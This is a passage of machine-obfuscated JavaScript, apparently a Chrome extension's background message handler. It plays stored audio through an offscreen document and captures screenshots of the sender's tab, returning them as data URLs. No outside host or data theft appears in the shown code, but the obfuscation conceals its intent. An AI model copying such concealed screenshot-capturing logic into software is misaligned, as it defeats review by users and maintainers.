        return _0x15b6e6[_0x2d0f52(0x451)](ensureOffscreenDocument)[_0x2d0f52(0x421)](_0x2a682f => {
            const _0x522699 = _0x2d0f52;
            _0x2a682f && chrome[_0x522699(0x2f1)][_0x522699(0x23a) + 'e']({ 'type': _0x15b6e6[_0x522699(0x2ae)] })[_0x522699(0x3e2)](() => {
            });
        }), ![];
    if (_0x15b6e6[_0x2d0f52(0x422)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x163)]))
        return chrome[_0x2d0f52(0x381)][_0x2d0f52(0x124)][_0x2d0f52(0x17f)]([_0x15b6e6[_0x2d0f52(0x1f9)]], _0x4e453c => {
            const _0x21be1a = _0x2d0f52, _0x5169da = { 'BpPXs': _0x15b6e6[_0x21be1a(0x163)] }, _0x4f4c49 = _0x4e453c[_0x21be1a(0x2e0) + _0x21be1a(0x11e)];
            _0x4f4c49 && _0x15b6e6[_0x21be1a(0x2cf)](ensureOffscreenDocument)[_0x21be1a(0x421)](_0x383325 => {
                const _0x3e4aed = _0x21be1a;
                _0x383325 && _0x15b6e6[_0x3e4aed(0x3b9)](setTimeout, () => {
                    const _0x3ce03f = _0x3e4aed;
                    chrome[_0x3ce03f(0x2f1)][_0x3ce03f(0x23a) + 'e']({
                        'type': _0x5169da[_0x3ce03f(0x3ea)],
                        'audioData': _0x4f4c49,
                        'volume': _0x5e945d[_0x3ce03f(0x3ec)]
                    })[_0x3ce03f(0x3e2)](() => {
                    });
                }, 0x18a * -0x6 + 0x1338 + 0x4cc * -0x2);
            });
        }), ![];
    if (_0x15b6e6[_0x2d0f52(0x2de)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x1e8)]))
        return _0x15b6e6[_0x2d0f52(0x2b9)](ensureOffscreenDocument)[_0x2d0f52(0x421)](_0x547e1c => {
            const _0x49e6ea = _0x2d0f52;
            _0x547e1c && chrome[_0x49e6ea(0x2f1)][_0x49e6ea(0x23a) + 'e']({ 'type': _0x15b6e6[_0x49e6ea(0x1e8)] })[_0x49e6ea(0x3e2)](() => {
            });
        }), ![];
    if (_0x15b6e6[_0x2d0f52(0x9c)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x1c1)])) {
        const _0x4ee558 = _0x1044ad && _0x1044ad[_0x2d0f52(0x8b)] ? _0x1044ad[_0x2d0f52(0x8b)]['id'] : null;
        return _0x15b6e6[_0x2d0f52(0x305)](captureScreenshot, _0x4ee558)[_0x2d0f52(0x421)](_0x289550 => {
            const _0x2319ee = _0x2d0f52;
            _0x15b6e6[_0x2319ee(0x2f9)](_0x3140ba, { 'dataUrl': _0x289550 });
        }), !![];
    }
    return ![];
});